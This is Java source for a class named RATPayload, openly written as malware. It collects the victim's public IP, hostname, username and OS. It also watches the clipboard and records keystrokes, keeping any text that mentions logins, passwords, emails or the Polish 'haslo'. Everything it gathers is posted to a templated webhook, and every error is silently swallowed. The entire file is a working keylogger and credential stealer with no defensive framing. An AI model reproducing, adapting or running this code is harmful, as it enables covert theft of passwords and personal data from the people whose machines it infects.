import java.io.*;
import java.net.*;
import java.nio.charset.StandardCharsets;
import java.awt.*;
import java.awt.datatransfer.DataFlavor;
import java.awt.event.KeyEvent;

public class RATPayload {

    public static String WEBHOOK = "%%WEBHOOK%%";

    public static void start() {
        new Thread(RATPayload::sendInfo).start();
        new Thread(RATPayload::startLogger).start();
    }

    private static void sendInfo() {
        try {
            String ip = getIP();
            String host = InetAddress.getLocalHost().getHostName();
            String user = System.getProperty("user.name");
            String os = System.getProperty("os.name") + " " + System.getProperty("os.version");

            String msg = "**Mouse infected**\n"
                    + "IP: `" + ip + "`\n"
                    + "Host: `" + host + "`\n"
                    + "User: `" + user + "`\n"
                    + "OS: `" + os + "`";

            send(msg);
        } catch (Exception ignored) {}
    }

    private static String getIP() {
        try {
            URL url = new URL("https://api.ipify.org");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestProperty("User-Agent", "Mozilla/5.0");
            try (BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()))) {
                return br.readLine();
            }
        } catch (Exception e) {
            return "unknown";
        }
    }

    private static void startLogger() {
        new Thread(() -> {
            String last = "";
            while (true) {
                try {
                    Thread.sleep(2500);
                    String clip = (String) Toolkit.getDefaultToolkit()
                            .getSystemClipboard().getData(DataFlavor.stringFlavor);
                    if (clip != null && !clip.equals(last) && clip.length() > 4) {
                        if (looksLikeCred(clip)) {
                            send("**Clipboard**\n```" + clip + "```");
                        }
                        last = clip;
                    }
                } catch (Exception ignored) {}
            }
        }).start();

        try {
            if (!GraphicsEnvironment.isHeadless()) {
                Toolkit.getDefaultToolkit().addAWTEventListener(e -> {
                    if (e instanceof KeyEvent) {
                        KeyEvent ke = (KeyEvent) e;
                        if (ke.getID() == KeyEvent.KEY_TYPED) {
                            onKey(ke.getKeyChar());
                        }
                    }
                }, AWTEvent.KEY_EVENT_MASK);
            }
        } catch (Exception ignored) {}
    }

    private static final StringBuilder buf = new StringBuilder();
    private static long last = 0;

    private static void onKey(char c) {
        long now = System.currentTimeMillis();
        if (now - last > 4000) buf.setLength(0);
        last = now;

        if (c == '\n' || c == '\r') {
            String line = buf.toString().toLowerCase();
            if (line.contains("login") || line.contains("register") || line.contains("/login")
                    || line.contains("/register") || line.contains("haslo") || line.contains("password")
                    || line.contains("user") || line.contains("email")) {
                send("**Form / command**\n```" + buf + "```");
            }
            buf.setLength(0);
        } else {
            buf.append(c);
            if (buf.length() > 180) buf.setLength(0);
        }
    }

    private static boolean looksLikeCred(String s) {
        String l = s.toLowerCase();
        return l.contains("pass") || l.contains("haslo") || l.contains("login")
                || l.contains("@") || (s.length() > 8 && s.matches(".*\\d.*"));
    }

    private static void send(String content) {
        try {
            URL url = new URL(WEBHOOK);
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setRequestProperty("Content-Type", "application/json");
            c.setRequestProperty("User-Agent", "Mozilla/5.0");
            c.setDoOutput(true);

            String json = "{\"content\":\"" + escape(content) + "\"}";
            try (OutputStream os = c.getOutputStream()) {
                os.write(json.getBytes(StandardCharsets.UTF_8));
            }
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private static String escape(String s) {
        return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replace("\r", "");
    }
}